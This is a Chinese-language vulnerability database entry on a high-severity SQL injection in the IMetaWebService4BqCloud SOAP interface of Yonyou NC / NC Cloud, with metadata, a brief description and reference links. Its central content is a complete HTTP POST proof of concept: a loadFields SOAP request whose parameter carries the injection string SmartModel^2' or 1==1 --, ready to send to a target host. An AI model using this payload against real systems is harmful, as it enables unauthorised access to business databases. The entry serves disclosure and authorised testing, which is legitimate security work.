---
title: 用友NC IMetaWebService4BqCloud 接口存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友NC
published: '2023-08-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/2208307c-a7be-4db3-a6ef-0ee0ad5bc5cd
biupoc_url: https://poc.biu.life/ti/hQpXJ7QdrskVgXiAhD4T8zdGWu1R0VtMa-UAl112HoNVgGH5ISNAFl5z-u24evy_yW_NPYtTZbISAq-1s7SBK5ZDDS4vNGqRrgnSHeDXhGq3RsCEsjVL
references:
- https://www.ddpoc.com/DVB-2025-8703.html
- https://www.aqtd.com/nd.jsp?id=5232
- https://cn-sec.com/archives/2161525.html
- https://www.cnblogs.com/0day-li/p/19007070
- https://cn-sec.com/archives/4839100.html
- https://github.com/novysodope/fupo_for_yonyou
- https://security.yonyou.com/#/noticeInfo?id=417
---

# 用友NC IMetaWebService4BqCloud 接口存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hQpXJ7QdrskVgXiAhD4T8zdGWu1R0VtMa-UAl112HoNVgGH5ISNAFl5z-u24evy_yW_NPYtTZbISAq-1s7SBK5ZDDS4vNGqRrgnSHeDXhGq3RsCEsjVL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友NC
- **收录日期**：2023-08-21
- **PoC 状态**：Public

## 描述

用友NC/NC Cloud IMetaWebService4BqCloud 接口存在SQL注入漏洞

## PoC

```http
POST /uapws/service/uap.pubitf.ae.meta.IMetaWebService4BqCloud HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 310
Content-Type: text/xml
Soapaction: urn:loadFields
User-Agent: Mozilla/5.0 (ZZ; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:imet="http://meta.ae.pubitf.uap/IMetaWebService4BqCloud"><soapenv:Header/><soapenv:Body><imet:loadFields><!--Optional:--><imet:string>SmartModel^2'+or+1%3d%3d1+--</imet:string></imet:loadFields></soapenv:Body></soapenv:Envelope>
```

独立文件：[`pocs/2023/2023_用友nc-imetawebservice4bqcloud-接口存在sql注入漏洞.http`](../../pocs/2023/2023_用友nc-imetawebservice4bqcloud-接口存在sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/2208307c-a7be-4db3-a6ef-0ee0ad5bc5cd
- https://www.ddpoc.com/DVB-2025-8703.html
- https://www.aqtd.com/nd.jsp?id=5232
- https://cn-sec.com/archives/2161525.html
- https://www.cnblogs.com/0day-li/p/19007070
- https://cn-sec.com/archives/4839100.html
- https://github.com/novysodope/fupo_for_yonyou
- https://security.yonyou.com/#/noticeInfo?id=417
